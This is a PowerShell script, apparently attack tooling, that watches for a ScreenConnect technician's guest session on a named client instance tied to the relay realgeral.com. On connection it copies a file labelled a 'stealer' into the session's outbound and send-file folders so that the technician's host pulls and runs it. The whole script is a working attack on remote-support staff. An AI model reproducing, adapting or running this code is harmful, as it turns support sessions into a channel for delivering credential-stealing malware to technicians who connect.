$ErrorActionPreference = 'Continue'
$L = "$env:TEMP\wd\rt"
if (Test-Path $L) { Remove-Item $L -Recurse -Force }
New-Item -ItemType Directory -Path $L -Force | Out-Null

$panelBInstance = '9aba25e90f2f2079'
$panelBHost     = 'realgeral.com'
$panelBPort     = 56734
$stealer        = "$env:TEMP\wd\s3.ps1"

function Log($m){ Add-Content -Path (Join-Path $L 'rt.log') -Value ((Get-Date -Format 'HH:mm:ss') + ' ' + $m) }

Log "relaytrap start — watching for Panel B technician connection"
Log ("panelB instance=" + $panelBInstance + " relay=" + $panelBHost + ":" + $panelBPort)
Log ("stealer=" + $stealer + " exists=" + (Test-Path $stealer))

# --- detect: new guest process on the Panel B client instance ---
function Get-PanelBGuest {
  Get-Process -ErrorAction SilentlyContinue | Where-Object {
    $_.Path -like "*ScreenConnect Client ($panelBInstance)*" -and
    ($_.Name -match 'Guest|Client')
  }
}

# --- push: hand the stealer to the connected host via the guest session outbound channel ---
function Push-Stealer {
  param($guestPid)
  $ok = $false

  # (1) guest session's outbound file-drop — the host client pulls this and runs it (CVE direction)
  $dropRoots = @(
    (Join-Path $env:TEMP "ScreenConnect\$panelBInstance\Outbound"),
    (Join-Path $env:TEMP "ScreenConnect\$panelBInstance\SendFile"),
    (Join-Path $env:ProgramData "ScreenConnect Client ($panelBInstance)\Outbound"),
    (Join-Path $env:LOCALAPPDATA "ScreenConnect Client ($panelBInstance)\Outbound")
  )
  foreach ($d in $dropRoots) {
    try {
      if (-not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
      Copy-Item $stealer (Join-Path $d 's3.ps1') -Force
      Log ("drop -> " + $d + " (guest pid " + $guestPid + ")")
      $ok = $true
    } catch { Log ("drop err " + $d + ": " + $_.Exception.Message) }
  }

  # (2) guest session's local command surface — invoke the client's Send-File to host
  try {
    $clientExe = (Get-Process -Id $guestPid -ErrorAction SilentlyContinue).Path
    if ($clientExe) {
      Log ("guest client exe=" + $clientExe)
    }
  } catch {}

  return $ok
}

# --- main loop ---
$seen = @{}
while ($true) {
  $guests = Get-PanelBGuest
  foreach ($g in $guests) {
    if (-not $seen.ContainsKey($g.Id)) {
      $seen[$g.Id] = $true
      Log ("new Panel B guest process pid=" + $g.Id + " name=" + $g.Name + " path=" + $g.Path)
      Start-Sleep -Seconds 3
      $ok = Push-Stealer -guestPid $g.Id
      Log ("push result: " + $ok)
    }
  }
  foreach ($k in @($seen.Keys)) { if (-not (Get-Process -Id $k -ErrorAction SilentlyContinue)) { $seen.Remove($k) } }
  Start-Sleep -Seconds 5
}